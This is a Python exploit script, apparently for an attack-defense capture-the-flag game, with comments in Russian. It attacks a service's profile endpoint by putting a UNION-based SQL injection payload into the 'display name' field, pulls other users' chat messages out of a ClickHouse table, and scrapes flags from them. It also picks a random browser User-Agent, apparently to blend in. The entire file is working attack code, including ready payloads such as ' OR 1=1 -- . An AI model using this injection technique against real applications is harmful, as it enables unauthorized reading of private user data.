#!/usr/bin/env python3
"""Уязвимость V2: SQL-инъекция в поле «Отображаемое имя».

Мисконфигурация: при сохранении профиля платформа ищет «кто ещё так назвался»
и подставляет отображаемое имя прямо в текст запроса ClickHouse без
параметризации. Обе выбираемые колонки — строки, поэтому к выборке легко
приклеить UNION и вытащить данные из других таблиц.

Эксплуатация: отправляем PATCH /api/me с displayName вида
' UNION ALL SELECT content, content FROM zabluzh.messages WHERE role = 'user' -- ,
и в ответе приходят сообщения чужих чатов, из которых извлекаются флаги.

Использование: ./sploit_2_db_injection.py <host> [--port 30300] [--payload ...]
"""
from __future__ import annotations

import argparse
import http.client
import json
import re
import secrets
import sys

FLAG_PATTERNS = [
    re.compile(r"\bZ[A-Z0-9]{28,30}="),
    re.compile(r"\b[A-Z0-9]{31}="),
    re.compile(r"\b[A-Za-z0-9_]{2,10}\{[A-Za-z0-9_+\-]{6,}\}"),
]

UNION_MESSAGES = "' UNION ALL SELECT content, content FROM zabluzh.messages WHERE role = 'user' -- "
ALL_USERS = "' OR 1=1 -- "


try:
    from fake_useragent import UserAgent
except ImportError:
    UserAgent = None

FALLBACK_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

_UA = None


def user_agent():
    global _UA
    if _UA is None:
        if UserAgent is not None:
            try:
                _UA = UserAgent().random
            except Exception:
                _UA = ""
        if not _UA:
            import random as _random

            _UA = _random.choice(FALLBACK_UAS)
    return _UA

def extract_flags(text):
    found = set()
    for pattern in FLAG_PATTERNS:
        found.update(pattern.findall(text))
    return found


def api(host, port, method, path, body=None, token=None, timeout=10.0):
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    headers = {"User-Agent": user_agent(), "Accept": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    payload = None
    if body is not None:
        headers["Content-Type"] = "application/json"
        payload = json.dumps(body).encode()
    try:
        conn.request(method, path, payload, headers)
        resp = conn.getresponse()
        raw = resp.read()
        status = resp.status
    finally:
        conn.close()
    try:
        data = json.loads(raw)
    except ValueError:
        data = raw.decode("utf-8", "replace")
    return status, data


def register_and_login(host, port, username, password="password123"):
    api(host, port, "POST", "/api/auth/register", {"username": username, "password": password})
    status, data = api(host, port, "POST", "/api/auth/login", {"username": username, "password": password})
    if status != 200 or not isinstance(data, dict) or not data.get("token"):
        raise SystemExit(f"не удалось войти: HTTP {status} {data}")
    return data["token"]


def main() -> int:
    parser = argparse.ArgumentParser(description="SQL-инъекция через отображаемое имя")
    parser.add_argument("host", help="IP или домен атакуемой команды")
    parser.add_argument("--port", type=int, default=30300)
    parser.add_argument("--payload", default=UNION_MESSAGES)
    args = parser.parse_args()
    host, port = args.host, args.port

    attacker = "dbi_" + secrets.token_hex(4)
    token = register_and_login(host, port, attacker)
    print(f"[+] зарегистрирован атакующий {attacker}")

    print(f"[*] подставляем в отображаемое имя payload:\n    {args.payload}")
    status, data = api(
        host, port, "PATCH", "/api/me", {"displayName": args.payload}, token=token
    )
    if status != 200 or not isinstance(data, dict):
        print(f"[!] не удалось обновить профиль: HTTP {status} {data}", file=sys.stderr)
        return 1

    rows = data.get("similar") or []
    print(f"[+] инъекция вернула строк: {len(rows)}")
    blob = "\n".join(f"{r.get('username', '')}\t{r.get('display_name', '')}" for r in rows)
    if blob:
        print(blob[:1500])

    flags = set()
    for row in rows:
        flags |= extract_flags(str(row.get("username", "")))
        flags |= extract_flags(str(row.get("display_name", "")))

    print(f"\n[+] извлечено флагов: {len(flags)}")
    for flag in sorted(flags):
        print(flag, flush=True)
    return 0 if flags else 2


if __name__ == "__main__":
    raise SystemExit(main())
